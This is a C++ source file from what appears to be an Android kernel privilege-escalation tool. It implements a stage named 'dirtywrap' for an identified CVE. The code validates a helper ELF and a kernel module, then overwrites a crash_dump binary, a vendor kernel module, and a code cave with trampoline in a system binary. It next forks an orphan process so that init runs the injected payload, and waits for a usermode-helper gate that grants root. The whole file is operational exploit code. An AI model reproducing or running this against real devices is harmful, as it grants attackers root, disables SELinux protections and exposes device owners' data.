#include "session/backend/cve_2026_145930/dirtywrap_procedure.hpp"

#include "attack/ops.hpp"
#include "platform/io.hpp"
#include "profile/model.h"
#include "session/backend/cve_2026_145930/crash_dump_bridge.hpp"
#include "session/backend/cve_2026_145930/elf64_aarch64.hpp"
#include "session/backend/cve_2026_145930/hook_planner.hpp"
#include "session/backend/cve_2026_145930/init_payload_builder.hpp"
#include "session/backend/cve_2026_145930/init_payload_linked_adapter.hpp"
#include "session/backend/cve_2026_145930/ktls_platform.hpp"
#include "session/backend/cve_2026_145930/module_image_patcher.hpp"
#include "session/backend/cve_2026_145930/patch_transaction.hpp"
#include "session/backend/cve_2026_145930/umh_gate.hpp"
#include "session/exploit_session.hpp"
#include "session/handoff_probe.hpp"
#include "session/root_preflight.hpp"
#include "session/runtime_config.h"
#include "session/umh_gate_service.hpp"
#include "support/bytes.hpp"
#include "support/logging.h"
#include "support/native_resource.hpp"
#include "support/run_state.hpp"

#include <array>
#include <cerrno>
#include <chrono>
#include <cstddef>
#include <cstdint>
#include <expected>
#include <fcntl.h>
#include <limits>
#include <optional>
#include <signal.h>
#include <span>
#include <string>
#include <string_view>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>
#include <utility>
#include <vector>

namespace lsprivilege::session::backend::dirtywrap {
    namespace {
        constexpr std::uint16_t kElfMachineAarch64 = 183;
        constexpr std::uint16_t kElfTypeRelocatable = 1;
        constexpr std::uint16_t kElfTypeExecutable = 2;
        constexpr std::uint32_t kProgramTypeLoad = 1;
        constexpr std::uint32_t kProgramTypeDynamic = 2;
        constexpr std::uint32_t kProgramTypeInterp = 3;
        constexpr std::uint16_t kProgramHeaderMinSize = 56;
        constexpr std::size_t kElfHeaderMinSize = 64;
        constexpr int32_t kTriggerKillReapAttempts = 100;

        enum class ArtifactError : std::uint8_t {
            Ok = 0,
            Empty,
            TooLarge,
            BadHeader,
            BadType,
            BadMachine,
            BadProgramHeaders,
            ForbiddenSegment,
            MissingLoad,
        };

        using FileReadError = lsprivilege::platform::BoundedReadError;

        using TriggerOutcome = DirtyWrapTriggerOutcome;
        [[nodiscard]] std::string_view as_view(const std::string &text) noexcept {
            return std::string_view(text.data(), text.size());
        }

        [[nodiscard]] bool valid_elf_ident(
                std::span<const std::byte> bytes) noexcept {
            return bytes.size() >= kElfHeaderMinSize &&
                   bytes[0] == std::byte{0x7F} &&
                   bytes[1] == std::byte{0x45} &&
                   bytes[2] == std::byte{0x4C} &&
                   bytes[3] == std::byte{0x46} &&
                   std::to_integer<unsigned int>(bytes[4]) == 2U &&
                   std::to_integer<unsigned int>(bytes[5]) == 1U &&
                   std::to_integer<unsigned int>(bytes[6]) == 1U;
        }

        [[nodiscard]] ArtifactError validate_helper_elf(
                std::span<const std::byte> bytes) noexcept {
            if (bytes.empty()) return ArtifactError::Empty;
            if (bytes.size() > kDirtyWrapHelperMaxBytes) {
                return ArtifactError::TooLarge;
            }
            if (!valid_elf_ident(bytes)) return ArtifactError::BadHeader;
            std::uint16_t type = 0;
            std::uint16_t machine = 0;
            if (!support::read_le(bytes, 16U, type) ||
                !support::read_le(bytes, 18U, machine)) {
                return ArtifactError::BadHeader;
            }
            if (type != kElfTypeExecutable) return ArtifactError::BadType;
            if (machine != kElfMachineAarch64) {
                return ArtifactError::BadMachine;
            }
            std::uint64_t phoff = 0;
            std::uint16_t phentsize = 0;
            std::uint16_t phnum = 0;
            if (!support::read_le(bytes, 32U, phoff) ||
                !support::read_le(bytes, 54U, phentsize) ||
                !support::read_le(bytes, 56U, phnum)) {
                return ArtifactError::BadHeader;
            }
            if (phnum == 0U || phentsize < kProgramHeaderMinSize) {
                return ArtifactError::BadProgramHeaders;
            }
            const std::uint64_t table_size =
                    static_cast<std::uint64_t>(phnum) *
                    static_cast<std::uint64_t>(phentsize);
            const std::uint64_t file_size =
                    static_cast<std::uint64_t>(bytes.size());
            if (phoff > file_size || table_size > file_size - phoff) {
                return ArtifactError::BadProgramHeaders;
            }
            bool has_load = false;
            for (std::uint16_t index = 0; index < phnum; ++index) {
                const std::uint64_t entry_offset =
                        phoff + static_cast<std::uint64_t>(index) *
                                        static_cast<std::uint64_t>(phentsize);
                std::uint32_t p_type = 0;
                if (!support::read_le(bytes,
                                 static_cast<std::size_t>(entry_offset),
                                 p_type)) {
                    return ArtifactError::BadProgramHeaders;
                }
                if (p_type == kProgramTypeDynamic ||
                    p_type == kProgramTypeInterp) {
                    return ArtifactError::ForbiddenSegment;
                }
                if (p_type == kProgramTypeLoad) has_load = true;
            }
            return has_load ? ArtifactError::Ok : ArtifactError::MissingLoad;
        }

        [[nodiscard]] ArtifactError validate_module_elf(
                std::span<const std::byte> bytes) noexcept {
            if (bytes.empty()) return ArtifactError::Empty;
            if (bytes.size() > kDirtyWrapModuleMaxBytes) {
                return ArtifactError::TooLarge;
            }
            if (!valid_elf_ident(bytes)) return ArtifactError::BadHeader;
            std::uint16_t type = 0;
            std::uint16_t machine = 0;
            if (!support::read_le(bytes, 16U, type) ||
                !support::read_le(bytes, 18U, machine)) {
                return ArtifactError::BadHeader;
            }
            if (type != kElfTypeRelocatable) return ArtifactError::BadType;
            if (machine != kElfMachineAarch64) {
                return ArtifactError::BadMachine;
            }
            return ArtifactError::Ok;
        }

        [[nodiscard]] TriggerOutcome trigger_init_orphan(
                std::int32_t &error_number) noexcept {
            error_number = 0;
            const pid_t child = ::fork();
            if (child < 0) {
                error_number = errno;
                return TriggerOutcome::ForkFailed;
            }
            if (child == 0) {
                /* Async-signal-safe path: fork the orphan and exit. */
                const pid_t grandchild = ::fork();
                if (grandchild == 0) {
                    _exit(0);
                }
                _exit(grandchild < 0 ? 1 : 0);
            }

            const auto deadline =
                    std::chrono::steady_clock::now() +
                    std::chrono::milliseconds(
                            static_cast<std::int64_t>(
                                    kDirtyWrapTriggerParentWaitMs));
            for (;;) {
                int32_t status = 0;
                const pid_t waited = ::waitpid(child, &status, WNOHANG);
                if (waited == child) {
                    if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
                        return TriggerOutcome::Ok;
                    }
                    return TriggerOutcome::ChildFailed;
                }
                if (waited < 0) {
                    if (errno == EINTR) continue;
                    error_number = errno;
                    return TriggerOutcome::WaitFailed;
                }
                if (std::chrono::steady_clock::now() >= deadline) {
                    (void) ::kill(child, SIGKILL);
                    for (int32_t attempt = 0;
                         attempt < kTriggerKillReapAttempts; ++attempt) {
                        const pid_t reaped =
                                ::waitpid(child, nullptr, WNOHANG);
                        if (reaped == child) break;
                        if (reaped < 0) {
                            if (errno == EINTR) continue;
                            break;
                        }
                        (void) ::usleep(1000U);
                    }
                    return TriggerOutcome::TimedOut;
                }
                (void) ::usleep(1000U);
            }
        }
    } // namespace

    StageResult DirtyWrapProcedure::run(
            ExploitSession &session,
            const profile::kernel_offsets &decoded,
            const char *debug_dir, bool force_attack,
            const DirtyWrapConfig &config) {
        support::run_state::enter("preflight");
        if (session.umh_gate.has_value()) {
            pr_warning("dirtywrap: existing UMH gate state present; refusing to overwrite\n");
            return StageResult::CleanSkip;
        }
        const DirtyWrapConfigError config_error =
                validate_dirtywrap_config(config);
        if (config_error != DirtyWrapConfigError::Ok) {
            pr_warning("dirtywrap: invalid config trigger_ms=%u helper_ms=%u error=%u\n",
                       static_cast<unsigned int>(config.trigger_timeout_ms),
                       static_cast<unsigned int>(config.helper_timeout_ms),
                       static_cast<unsigned int>(config_error));
            return StageResult::CleanSkip;
        }

        struct utsname uts{};
        if (::uname(&uts) != 0) {
            pr_warning("dirtywrap: uname failed errno=%d\n", errno);
            return StageResult::CleanSkip;
        }
        const std::string_view actual_release(uts.release);
        const std::expected<std::string_view, DirtyWrapKmiError>
                module_filename =
                        module_filename_for_release(actual_release);
        if (!module_filename.has_value()) {
            pr_warning("dirtywrap: unsupported kernel release %s (error=%u)\n",
                       uts.release,
                       static_cast<unsigned int>(module_filename.error()));
            return StageResult::CleanSkip;
        }

        config::RuntimeConfig &runtime = config::runtime_config_snapshot();
        if (runtime.init() != 0) {
            pr_warning("dirtywrap: runtime config init failed\n");
            return StageResult::CleanSkip;
        }
        if (debug_dir != nullptr && debug_dir[0] != '\0') {
            runtime.debug_dir = debug_dir;
        }
        profile::kernel_offsets runtime_profile = decoded;
        runtime_profile.uname_r = uts.release;
        session.profile = profile::TargetProfile::from(&runtime_profile);

        if (should_skip_rooted_attack(force_attack)) {
            pr_warning("%s already has root; skipping exploit "
                       "(cold boot for a clean run, or enable the forced test)\n",
                       runtime.is_apatch() ? "APatch" : "KernelSU");
            support::run_state::complete("preflight");
            return StageResult::Done;
        }

        if (dirtywrap_validate_path(as_view(runtime.root_script_path),
                                    kModulePathCapacity) !=
            DirtyWrapPathError::Ok) {
            pr_warning("dirtywrap: root script path exceeds module field capacity\n");
            return StageResult::CleanSkip;
        }

        const auto helper_path_result = dirtywrap_artifact_path(
                as_view(runtime.home_dir), kDirtyWrapHelperFilename,
                CrashDumpBridge::kMaxPathLength);
        if (!helper_path_result.has_value()) {
            pr_warning("dirtywrap: helper artifact path invalid (error=%u home=%s)\n",
                       static_cast<unsigned int>(helper_path_result.error()),
                       runtime.home_dir.c_str());
            return StageResult::CleanSkip;
        }
        const auto module_path_result = dirtywrap_artifact_path(
                as_view(runtime.home_dir), *module_filename,
                CrashDumpBridge::kMaxPathLength);
        if (!module_path_result.has_value()) {
            pr_warning("dirtywrap: module artifact path invalid (error=%u home=%s)\n",
                       static_cast<unsigned int>(module_path_result.error()),
                       runtime.home_dir.c_str());
            return StageResult::CleanSkip;
        }
        const std::string &helper_path = *helper_path_result;
        const std::string &module_path = *module_path_result;

        attack::write_root_script();
        {
            support::UniqueFd root_script_fd(::open(
                    runtime.root_script_path.c_str(),
                    O_RDONLY | O_CLOEXEC));
            if (!root_script_fd.valid()) {
                pr_warning("dirtywrap: root script %s is not readable errno=%d\n",
                           runtime.root_script_path.c_str(), errno);
                return StageResult::CleanSkip;
            }
        }

        std::vector<std::byte> helper_bytes;
        std::int32_t read_error = 0;
        const FileReadError helper_read = lsprivilege::platform::read_file_bounded(
                helper_path, kDirtyWrapHelperMaxBytes, helper_bytes,
                read_error);
        if (helper_read != FileReadError::Ok) {
            pr_warning("dirtywrap: read helper %s failed (error=%u errno=%d)\n",
                       helper_path.c_str(),
                       static_cast<unsigned int>(helper_read), read_error);
            return StageResult::CleanSkip;
        }
        if (const ArtifactError artifact = validate_helper_elf(helper_bytes);
            artifact != ArtifactError::Ok) {
            pr_warning("dirtywrap: invalid helper %s (error=%u)\n",
                       helper_path.c_str(),
                       static_cast<unsigned int>(artifact));
            return StageResult::CleanSkip;
        }

        std::vector<std::byte> module_bytes;
        const FileReadError module_read = lsprivilege::platform::read_file_bounded(
                module_path, kDirtyWrapModuleMaxBytes, module_bytes,
                read_error);
        if (module_read != FileReadError::Ok) {
            pr_warning("dirtywrap: read module %s failed (error=%u errno=%d)\n",
                       module_path.c_str(),
                       static_cast<unsigned int>(module_read), read_error);
            return StageResult::CleanSkip;
        }
        if (const ArtifactError artifact = validate_module_elf(module_bytes);
            artifact != ArtifactError::Ok) {
            pr_warning("dirtywrap: invalid module %s (error=%u)\n",
                       module_path.c_str(),
                       static_cast<unsigned int>(artifact));
            return StageResult::CleanSkip;
        }

        const std::expected<LinkedInitPayloadTemplate,
                            InitPayloadAdapterError>
                linked_result = read_linked_init_payload_template();
        if (!linked_result.has_value()) {
            pr_warning("dirtywrap: linked init payload unavailable (error=%u)\n",
                       static_cast<unsigned int>(linked_result.error()));
            return StageResult::CleanSkip;
        }
        const LinkedInitPayloadTemplate &linked = *linked_result;
        if (linked.payload_length == 0 ||
            static_cast<std::uint64_t>(linked.template_bytes.size()) !=
                    linked.payload_length) {
            pr_warning("dirtywrap: linked init payload metadata invalid\n");
            return StageResult::CleanSkip;
        }

        const std::int64_t page_size_value = platform::query_page_size();
        if (page_size_value <= 0) {
            pr_warning("dirtywrap: query page size failed errno=%d\n", errno);
            return StageResult::CleanSkip;
        }
        const std::uint64_t page_size =
                static_cast<std::uint64_t>(page_size_value);

        const std::string crash_dump_path(kDirtyWrapCrashDumpPath);
        support::UniqueFd crash_dump_fd(
                ::open(crash_dump_path.c_str(), O_RDONLY | O_CLOEXEC));
        if (!crash_dump_fd.valid()) {
            pr_warning("dirtywrap: open %s failed errno=%d\n",
                       crash_dump_path.c_str(), errno);
            return StageResult::CleanSkip;
        }
        auto crash_dump_parsed =
                elf::Elf64Image::parse_fd(crash_dump_fd.get());
        if (!crash_dump_parsed.has_value()) {
            pr_warning("dirtywrap: parse %s failed (error=%u)\n",
                       crash_dump_path.c_str(),
                       static_cast<unsigned int>(crash_dump_parsed.error()));
            return StageResult::CleanSkip;
        }
        elf::Elf64Image &crash_dump_image = *crash_dump_parsed;
        if (crash_dump_image.bytes().size() < helper_bytes.size()) {
            pr_warning("dirtywrap: crash_dump image smaller than helper\n");
            return StageResult::CleanSkip;
        }

        support::UniqueFd hook_target_fd;
        std::optional<elf::Elf64Image> hook_target_image;
        HookPlacementPlan plan{};
        for (const DirtyWrapHookCandidate &candidate :
             kDirtyWrapHookCandidates) {
            const std::string candidate_path(candidate.path);
            support::UniqueFd candidate_fd(
                    ::open(candidate_path.c_str(), O_RDONLY | O_CLOEXEC));
            if (!candidate_fd.valid()) {
                pr_warning("dirtywrap: hook candidate %s open failed errno=%d\n",
                           candidate_path.c_str(), errno);
                continue;
            }
            auto candidate_parsed =
                    elf::Elf64Image::parse_fd(candidate_fd.get());
            if (!candidate_parsed.has_value()) {
                pr_warning("dirtywrap: hook candidate %s parse failed (error=%u)\n",
                           candidate_path.c_str(),
                           static_cast<unsigned int>(
                                   candidate_parsed.error()));
                continue;
            }
            const std::expected<HookPlacementPlan, HookPlanError>
                    plan_result = plan_hook_placement(
                            *candidate_parsed, candidate.symbol,
                            linked.payload_length, page_size);
            if (!plan_result.has_value()) {
                pr_warning("dirtywrap: hook candidate %s plan failed (error=%u)\n",
                           candidate_path.c_str(),
                           static_cast<unsigned int>(plan_result.error()));
                continue;
            }
            if (!hook_plan_fits_image(*candidate_parsed, *plan_result,
                                      linked.payload_length)) {
                pr_warning("dirtywrap: hook candidate %s plan outside image\n",
                           candidate_path.c_str());
                continue;
            }
            hook_target_fd = std::move(candidate_fd);
            hook_target_image.emplace(std::move(*candidate_parsed));
            plan = *plan_result;
            break;
        }
        if (!hook_target_fd.valid() || !hook_target_image.has_value()) {
            pr_warning("dirtywrap: no usable hook target candidate found\n");
            return StageResult::CleanSkip;
        }
        elf::Elf64Image &hook_image = *hook_target_image;

        std::string vendor_path;
        for (const std::string_view candidate_view : kDirtyWrapVendorTargets) {
            const std::string candidate(candidate_view);
            if (dirtywrap_validate_path(candidate_view,
                                        CrashDumpBridge::kMaxPathLength) !=
                        DirtyWrapPathError::Ok ||
                static_cast<std::uint64_t>(candidate_view.size()) >=
                        linked.metadata.ko_target_path_capacity) {
                pr_info("dirtywrap: vendor target path unsupported %s\n",
                        candidate.c_str());
                continue;
            }
            if (::access(candidate.c_str(), F_OK) != 0) {
                pr_info("dirtywrap: vendor target unavailable %s errno=%d\n",
                        candidate.c_str(), errno);
                continue;
            }
            vendor_path = candidate;
            break;
        }
        if (vendor_path.empty()) {
            pr_warning("dirtywrap: no accessible vendor target found\n");
            return StageResult::CleanSkip;
        }

        std::optional<UmhGate> gate;
        BuiltInitPayload built_payload{};
        std::array<std::byte, static_cast<std::size_t>(kHookBlockSize)>
                trampoline_replacement{};
        std::optional<CrashDumpBridge> bridge;
        PatchTransaction transaction;
        bool patch_attempted = false;
        bool trigger_attempted = false;

        auto cleanup_gate = [&]() noexcept {
            if (!gate.has_value() || !gate->setup_complete()) {
                gate.reset();
                return;
            }
            const UmhGateReleaseResult released = release_umh_gate(
                    gate, UmhGateReleaseMode::CancelAndCleanup);
            if (released.cancel != UmhGateError::Ok) {
                pr_warning("dirtywrap: gate cancel failed (error=%u)\n",
                           static_cast<unsigned int>(released.cancel));
            }
            if (released.cleanup != UmhGateError::Ok) {
                pr_warning("dirtywrap: gate cleanup failed (error=%u)\n",
                           static_cast<unsigned int>(released.cleanup));
            }
        };

        auto fail_with_cleanup = [&]() -> StageResult {
            const DisarmResult disarm_result = transaction.disarm();
            const bool regions_clean = disarm_result.clean();
            bool transaction_destroyed = false;
            if (!regions_clean) {
                pr_warning("dirtywrap: disarm left %zu dirty region(s)\n",
                           disarm_result.dirty_regions.size());
                for (const RegionId region : disarm_result.dirty_regions) {
                    pr_warning("dirtywrap: dirty region id=%u\n",
                               static_cast<unsigned int>(region));
                }
            } else if (!transaction.destroy()) {
                pr_warning("dirtywrap: transaction destroy refused after clean disarm\n");
            } else {
                transaction_destroyed = true;
            }
            cleanup_gate();
            bool selinux_permissive = false;
            bool selinux_unknown = false;
            if (trigger_attempted) {
                selinux_permissive = attack::check_selinux_off() != 0;
                if (!selinux_permissive) {
                    selinux_unknown = !attack::enforce_readable();
                }
                if (selinux_permissive) {
                    pr_warning("dirtywrap: SELinux is still permissive after trigger failure; reboot required\n");
                } else if (selinux_unknown) {
                    pr_warning("dirtywrap: SELinux state unreadable after trigger failure; reboot required\n");
                }
            }
            return dirtywrap_failure_result(DirtyWrapFailureState{
                    .patch_attempted = patch_attempted,
                    .trigger_attempted = trigger_attempted,
                    .regions_clean = regions_clean,
                    .transaction_destroyed = transaction_destroyed,
                    .selinux_permissive = selinux_permissive,
                    .selinux_unknown = selinux_unknown});
        };

        auto gate_result = setup_dirtywrap_umh_gate(
                as_view(runtime.home_dir), kDirtyWrapInitMutexBasePath);
        if (!gate_result.has_value()) {
            pr_warning("dirtywrap: gate setup failed (error=%u home=%s)\n",
                       static_cast<unsigned int>(gate_result.error()),
                       runtime.home_dir.c_str());
            return StageResult::CleanSkip;
        }
        gate.emplace(std::move(*gate_result));

        if (dirtywrap_validate_path(as_view(gate->entry_path()),
                                    kModulePathCapacity) !=
                    DirtyWrapPathError::Ok ||
            dirtywrap_validate_path(as_view(gate->gate_dir()),
                                    kModulePathCapacity) !=
                    DirtyWrapPathError::Ok) {
            pr_warning("dirtywrap: gate path exceeds module field capacity\n");
            return fail_with_cleanup();
        }
        const std::string &mutex_path = gate->auxiliary_path();
        if (dirtywrap_validate_path(
                    as_view(mutex_path),
                    static_cast<std::size_t>(
                            linked.metadata.mutex_path_capacity)) !=
            DirtyWrapPathError::Ok) {
            pr_warning("dirtywrap: init mutex path exceeds payload field capacity\n");
            return fail_with_cleanup();
        }
        if (dirtywrap_validate_path(
                    as_view(vendor_path),
                    static_cast<std::size_t>(
                            linked.metadata.ko_target_path_capacity)) !=
            DirtyWrapPathError::Ok) {
            pr_warning("dirtywrap: vendor target path exceeds payload field capacity\n");
            return fail_with_cleanup();
        }

        std::vector<std::byte> patched_module = module_bytes;
        const ModuleImagePaths module_paths{
                as_view(gate->entry_path()),
                as_view(runtime.root_script_path),
                as_view(gate->gate_dir()),
        };
        const auto module_patch = patch_module_image_paths(
                std::span<std::byte>(patched_module.data(),
                                     patched_module.size()),
                module_paths);
        if (!module_patch.has_value()) {
            pr_warning("dirtywrap: patch module image failed (error=%u)\n",
                       static_cast<unsigned int>(module_patch.error()));
            return fail_with_cleanup();
        }

        InitPayloadBuildRequest payload_request;
        payload_request.template_bytes = linked.template_bytes;
        payload_request.metadata = linked.metadata;
        payload_request.paths = InitPayloadPaths{
                as_view(mutex_path), as_view(vendor_path)};
        payload_request.payload_vaddr = plan.code_cave.virtual_address;
        payload_request.hook_vaddr = plan.hook_vaddr;
        payload_request.relocated_instruction = plan.original_instruction;
        auto built_result = build_init_payload(payload_request);
        if (!built_result.has_value()) {
            pr_warning("dirtywrap: build init payload failed (error=%u)\n",
                       static_cast<unsigned int>(built_result.error()));
            return fail_with_cleanup();
        }
        built_payload = std::move(*built_result);
        if (built_payload.payload.size() != linked.template_bytes.size() ||
            static_cast<std::uint64_t>(built_payload.payload.size()) !=
                    linked.payload_length) {
            pr_warning("dirtywrap: built init payload size mismatch\n");
            return fail_with_cleanup();
        }

        const std::size_t in_block =
                static_cast<std::size_t>(plan.in_block_position);
        trampoline_replacement = plan.original_block;
        if (in_block + 4U > trampoline_replacement.size()) {
            pr_warning("dirtywrap: hook block position out of range\n");
            return fail_with_cleanup();
        }
        for (unsigned int index = 0; index < 4U; ++index) {
            trampoline_replacement[in_block + index] =
                    static_cast<std::byte>(
                            (built_payload.hook_branch >> (8U * index)) &
                            0xFFU);
        }

        errno = 0;
        if (transaction.prepare() != 0) {
            pr_warning("dirtywrap: patch transaction prepare failed errno=%d\n",
                       errno);
            return fail_with_cleanup();
        }
        const RegisterResult crash_dump_region = transaction.register_region(
                crash_dump_fd.get(), 0,
                static_cast<std::uint64_t>(helper_bytes.size()));
        if (!crash_dump_region.ok()) {
            pr_warning("dirtywrap: register crash_dump region failed (error=%u errno=%d)\n",
                       static_cast<unsigned int>(crash_dump_region.error),
                       crash_dump_region.error_number);
            return fail_with_cleanup();
        }
        const RegisterResult cave_region = transaction.register_region(
                hook_target_fd.get(), plan.code_cave.file_offset,
                linked.payload_length);
        if (!cave_region.ok()) {
            pr_warning("dirtywrap: register hook cave region failed (error=%u errno=%d)\n",
                       static_cast<unsigned int>(cave_region.error),
                       cave_region.error_number);
            return fail_with_cleanup();
        }
        const RegisterResult trampoline_region =
                transaction.register_region(
                        hook_target_fd.get(),
                        plan.trampoline_file_offset, kHookBlockSize);
        if (!trampoline_region.ok()) {
            pr_warning("dirtywrap: register hook trampoline region failed (error=%u errno=%d)\n",
                       static_cast<unsigned int>(trampoline_region.error),
                       trampoline_region.error_number);
            return fail_with_cleanup();
        }

        auto patch_region = [&](RegionId region,
                                std::span<const std::byte> expected_current,
                                std::span<const std::byte> replacement,
                                const char *label) -> bool {
            patch_attempted = true;
            const PatchResult result = transaction.patch(
                    region, expected_current, replacement);
            if (result.ok()) return true;
            pr_warning("dirtywrap: patch %s failed (error=%u errno=%d step=%d)\n",
                       label, static_cast<unsigned int>(result.error),
                       result.error_number,
                       static_cast<std::int32_t>(result.writer_step));
            return false;
        };

        support::run_state::complete("preflight");

        support::run_state::enter("patch_helper");
        if (!patch_region(
                    crash_dump_region.id,
                    crash_dump_image.bytes().first(helper_bytes.size()),
                    std::span<const std::byte>(helper_bytes.data(),
                                               helper_bytes.size()),
                    "crash_dump")) {
            return fail_with_cleanup();
        }
        support::run_state::complete("patch_helper");

        support::run_state::enter("patch_module");
        bridge.emplace(kDirtyWrapCrashDumpPath, as_view(vendor_path),
                       config.helper_timeout_ms);
        if (!bridge->valid()) {
            pr_warning("dirtywrap: crash dump bridge invalid\n");
            return fail_with_cleanup();
        }
        const RegisterResult vendor_region = transaction.register_region(
                -1, 0, static_cast<std::uint64_t>(patched_module.size()),
                bridge->access());
        if (!vendor_region.ok()) {
            pr_warning("dirtywrap: register vendor region failed (error=%u errno=%d)\n",
                       static_cast<unsigned int>(vendor_region.error),
                       vendor_region.error_number);
            return fail_with_cleanup();
        }
        if (!patch_region(
                    vendor_region.id,
                    transaction.original_bytes(vendor_region.id),
                    std::span<const std::byte>(patched_module.data(),
                                               patched_module.size()),
                    "vendor")) {
            return fail_with_cleanup();
        }
        support::run_state::complete("patch_module");

        support::run_state::enter("patch_hook");
        if (!patch_region(
                    cave_region.id,
                    hook_image.bytes().subspan(
                            static_cast<std::size_t>(
                                    plan.code_cave.file_offset),
                            static_cast<std::size_t>(
                                    linked.payload_length)),
                    std::span<const std::byte>(built_payload.payload.data(),
                                               built_payload.payload.size()),
                    "hook_cave")) {
            return fail_with_cleanup();
        }
        if (!patch_region(
                    trampoline_region.id,
                    std::span<const std::byte>(plan.original_block.data(),
                                               plan.original_block.size()),
                    std::span<const std::byte>(
                            trampoline_replacement.data(),
                            trampoline_replacement.size()),
                    "hook_trampoline")) {
            return fail_with_cleanup();
        }
        support::run_state::complete("patch_hook");

        support::run_state::enter("trigger");
        std::int32_t trigger_error = 0;
        const TriggerOutcome trigger_outcome =
                trigger_init_orphan(trigger_error);
        trigger_attempted = dirtywrap_trigger_attempted(trigger_outcome);
        if (trigger_outcome != TriggerOutcome::Ok) {
            pr_warning("dirtywrap: trigger failed (outcome=%u errno=%d)\n",
                       static_cast<unsigned int>(trigger_outcome),
                       trigger_error);
            return fail_with_cleanup();
        }

        const UmhGateError ready_status =
                gate->wait_ready(config.trigger_timeout_ms);
        if (ready_status != UmhGateError::Ok) {
            pr_warning("dirtywrap: gate not ready within %u ms (error=%u)\n",
                       static_cast<unsigned int>(config.trigger_timeout_ms),
                       static_cast<unsigned int>(ready_status));
            return fail_with_cleanup();
        }
        support::run_state::complete("trigger");

        support::run_state::enter("disarm");
        const DisarmResult disarm_result = transaction.disarm();
        if (!disarm_result.clean()) {
            pr_warning("dirtywrap: disarm left %zu dirty region(s) after trigger\n",
                       disarm_result.dirty_regions.size());
            for (const RegionId region : disarm_result.dirty_regions) {
                pr_warning("dirtywrap: dirty region id=%u\n",
                           static_cast<unsigned int>(region));
            }
            return fail_with_cleanup();
        }
        if (!transaction.destroy()) {
            pr_warning("dirtywrap: transaction destroy refused after clean disarm\n");
            return fail_with_cleanup();
        }
        support::run_state::complete("disarm");

        session.umh_gate.emplace(std::move(*gate));
        gate.reset();
        return StageResult::Continue;
    }
} // namespace lsprivilege::session::backend::dirtywrap
